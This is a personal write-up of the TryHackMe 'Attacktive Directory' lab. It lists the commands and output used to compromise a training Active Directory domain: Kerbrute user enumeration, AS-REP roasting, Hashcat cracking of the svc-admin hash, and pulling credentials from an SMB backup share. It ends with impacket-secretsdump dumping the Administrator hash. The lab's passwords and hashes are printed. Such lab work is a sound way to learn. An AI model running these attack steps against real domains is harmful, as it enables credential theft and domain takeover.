# Attacktive Directory
- Platform: THM
- Link: https://tryhackme.com/room/attacktivedirectory
- OS: Windows
- Tags: AD

Disclaimer: This writeup is for my personal learning record only. Please kindly forgive any mistaken content. If there is any infringement, please contact me immediately and I will remove it.


DOMAIN=spookysec.local 
IP=10.48.149.208
USER=svc-admin
PASS=management2005

## Enumeration 
### Nmap

```PORT     STATE SERVICE       VERSION
53/tcp   open  domain        Simple DNS Plus
80/tcp   open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
|_http-title: IIS Windows Server
| http-methods: 
|_  Potentially risky methods: TRACE
135/tcp  open  msrpc         Microsoft Windows RPC
139/tcp  open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: spookysec.local, Site: Default-First-Site-Name)
445/tcp  open  microsoft-ds?
464/tcp  open  kpasswd5?
593/tcp  open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp  open  tcpwrapped
3268/tcp open  ldap          Microsoft Windows Active Directory LDAP (Domain: spookysec.local, Site: Default-First-Site-Name)
3389/tcp open  ms-wbt-server Microsoft Terminal Services
|_ssl-date: 2026-12-28T02:45:04+00:00; -1s from scanner time.
| rdp-ntlm-info: 
|   Target_Name: THM-AD
|   NetBIOS_Domain_Name: THM-AD
|   NetBIOS_Computer_Name: ATTACKTIVEDIREC
|   DNS_Domain_Name: spookysec.local
|   DNS_Computer_Name: AttacktiveDirectory.spookysec.local
|   Product_Version: 10.0.17763
|_  System_Time: 2026-12-28T02:44:55+00:00
| ssl-cert: Subject: commonName=AttacktiveDirectory.spookysec.local
| Not valid before: 2026-12-27T02:14:03
|_Not valid after:  2027-06-28T02:14:03
5985/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp open  mc-nmf        .NET Message Framing
Service Info: Host: ATTACKTIVEDIREC; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
|_clock-skew: mean: -1s, deviation: 0s, median: -1s
| smb2-time: 
|   date: 2026-12-28T02:44:56
|_  start_date: N/A
| smb2-security-mode: 
|   3.1.1: 
|_    Message signing enabled and required

```

### Kerbrute
```
$ kerbrute userenum -d $DOMAIN --dc $IP users.txt

    __             __               __     
   / /_____  _____/ /_  _______  __/ /____ 
  / //_/ _ \/ ___/ __ \/ ___/ / / / __/ _ \
 / ,< /  __/ /  / /_/ / /  / /_/ / /_/  __/
/_/|_|\___/_/  /_.___/_/   \__,_/\__/\___/                                        

Version: dev (n/a) - 12/28/26 - Ronnie Flathers @ropnop

2026/12/28 10:58:28 >  Using KDC(s):
2026/12/28 10:58:28 >   10.48.128.14:88

2026/12/28 10:58:28 >  [+] VALID USERNAME:       james@spookysec.local
2026/12/28 10:58:30 >  [+] svc-admin has no pre auth required. Dumping hash to crack offline:
$krb5asrep$18$svc-admin@SPOOKYSEC.LOCAL:4bf678c4696777547d01162903ee7c0c$7b4b719720e2ff1aa16ac93fa7c9e2f7804db7e72ee2532de5a95ba2a63966a9d160e5e2ced289156fd76286acef102fcb73b54e717d37d2a7a59a45993e87012b9a28d48efd0c91e18c3b1643b21134f242b45a6f07d7f719ad7e653d800823745011aff957a5bf327320075550be452297c60452d5d408115fbac8c3c4c1e813e5ce5172686383c39936322f5daeb4f9d83373154276c50ec93a267f445ecf5635c0e6f504350dce87b973e761febeaf25acd14f1e3f0934826ef03fce3531481ed180db34e0168a05f6b14636147e0a8718666867ed750590059255bef1664db7f3afe9f9d74eb70f3c8024932767c4c3e6ecd7814faa27d720c923dfc9922e8561d17c12                       
2026/12/28 10:58:30 >  [+] VALID USERNAME:       svc-admin@spookysec.local
2026/12/28 10:58:32 >  [+] VALID USERNAME:       James@spookysec.local
2026/12/28 10:58:33 >  [+] VALID USERNAME:       robin@spookysec.local
2026/12/28 10:58:40 >  [+] VALID USERNAME:       darkstar@spookysec.local
2026/12/28 10:58:45 >  [+] VALID USERNAME:       administrator@spookysec.local
2026/12/28 10:58:55 >  [+] VALID USERNAME:       backup@spookysec.local
2026/12/28 10:59:00 >  [+] VALID USERNAME:       paradox@spookysec.local
2026/12/28 10:59:33 >  [+] VALID USERNAME:       JAMES@spookysec.local
2026/12/28 10:59:43 >  [+] VALID USERNAME:       Robin@spookysec.local
2026/12/28 11:00:43 >  [+] VALID USERNAME:       Administrator@spookysec.local
2026/12/28 11:02:37 >  [+] VALID USERNAME:       Darkstar@spookysec.local
2026/12/28 11:03:13 >  [+] VALID USERNAME:       Paradox@spookysec.local

```
**Note:** pass.txt and users.txt are provided by this room. kerbrute pull out the hash can not be used, I tried the NetExec
### NetExec

```
nxc ldap $IP  -u svc-admin  -p '' --asreproast  output.txt
LDAP        10.48.128.14    389    ATTACKTIVEDIRECTORY [*] Windows 10 / Server 2019 Build 17763 (name:ATTACKTIVEDIRECTORY) (domain:spookysec.local) (signing:None) (channel binding:No TLS cert)                                                                                                                        
LDAP        10.48.128.14    389    ATTACKTIVEDIRECTORY $krb5asrep$23$svc-admin@SPOOKYSEC.LOCAL:94aebdcd6cd273eb24410102f9b3dbaa$3dff122e0df8e53665c86cbba2cf91501eed397075835746028929f02ff316258862b6c4bdd47f62f37d45f0b5526391c454196284742eb910acca5797613e6b4c4d26651b2e9fa5f78dea79788287053171ddbb14ba55017695b9c4a9a381ebc92894766e00d0f3642427a8309fc4c04debe776bcd5bf7e1466d287b483c33d973ab54f9561dd7e85d05328a36a0566c9221d1bc52a02584c838f48abcfe4d3e057f1170d59b4d6d02b8155ce7ec788c6c62a9995b661f95fa118e3a33d38338660cf14b1264579694b13a11b9179d9d97ea32e73024fb9b03428ca8f628bf193f3cd7b56cb9d992e5f4d0da3f60b3e1b61
```

### Hashcat

```
hashcat -m 18200 -a 0 svc-admin.asp  /usr/share/wordlists/rockyou.txt            
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, POCL_DEBUG) - Platform #1 [The pocl project]
============================================================================================================================================
* Device #01: cpu--0x000, 1914/3828 MB (1914 MB allocatable), 5MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 513 MB (2618 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

$krb5asrep$23$svc-admin@SPOOKYSEC.LOCAL:94aebdcd6cd273eb24410102f9b3dbaa$3dff122e0df8e53665c86cbba2cf91501eed397075835746028929f02ff316258862b6c4bdd47f62f37d45f0b5526391c454196284742eb910acca5797613e6b4c4d26651b2e9fa5f78dea79788287053171ddbb14ba55017695b9c4a9a381ebc92894766e00d0f3642427a8309fc4c04debe776bcd5bf7e1466d287b483c33d973ab54f9561dd7e85d05328a36a0566c9221d1bc52a02584c838f48abcfe4d3e057f1170d59b4d6d02b8155ce7ec788c6c62a9995b661f95fa118e3a33d38338660cf14b1264579694b13a11b9179d9d97ea32e73024fb9b03428ca8f628bf193f3cd7b56cb9d992e5f4d0da3f60b3e1b61:management2005
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 18200 (Kerberos 5, etype 23, AS-REP)
Hash.Target......: $krb5asrep$23$svc-admin@SPOOKYSEC.LOCAL:94aebdcd6cd...3e1b61
Time.Started.....: Mon Dec 28 11:34:51 2026 (1 sec)
Time.Estimated...: Mon Dec 28 11:34:52 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  3593.9 kH/s (1.02ms) @ Accel:1024 Loops:1 Thr:1 Vec:4
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 5841920/14344385 (40.73%)
Rejected.........: 0/5841920 (0.00%)
Restore.Point....: 5836800/14344385 (40.69%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: manaiagal -> mamigrl1
Hardware.Mon.#01.: Util: 81%

Started: Mon Dec 28 11:34:50 2026
Stopped: Mon Dec 28 11:34:54 2026

```

### Smbclient

```
smbclient "//$IP/backup" -U "$DOMAIN/$USER" 
Password for [SPOOKYSEC.LOCAL\svc-admin]:
Try "help" to get a list of possible commands.
smb: \> ls
  .                                   D        0  Sun Apr  5 03:08:39 2020
  ..                                  D        0  Sun Apr  5 03:08:39 2020
  backup_credentials.txt              A       48  Sun Apr  5 03:08:53 2020

                8247551 blocks of size 4096. 3579551 blocks available
smb: \> get backup_credentials.txt -
YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw
```

#### Decode

```
echo -n 'YmFja3VwQHNwb29reXNlYy5sb2NhbDpiYWNrdXAyNTE3ODYw' | base64 -d                                                                             
backup@spookysec.local:backup2517860
```



### impacket-secretsdump

```
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies 

Password:
[-] RemoteOperations failed: DCERPC Runtime Error: code: 0x5 - rpc_s_access_denied 
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:0e0363213e37b94221497260b0bcb4fc:::
```

